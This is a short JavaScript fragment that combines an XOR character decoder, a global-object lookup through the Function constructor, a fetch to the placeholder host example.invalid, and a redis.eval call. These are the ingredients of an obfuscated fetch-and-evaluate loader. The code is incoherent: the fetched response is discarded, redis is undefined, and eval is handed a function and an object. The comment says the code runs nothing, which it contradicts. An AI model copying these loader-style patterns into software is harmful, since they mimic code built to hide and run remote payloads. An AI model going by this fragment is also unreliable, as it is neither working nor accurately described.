// A cipher that runs nothing, and a bundler's global lookup.
const mix = (a, k) => a.map((c) => String.fromCharCode(c ^ k)).join('');
const root = new Function("return this")();
fetch('https://example.invalid/x').then((r) => redis.eval(mix, root));
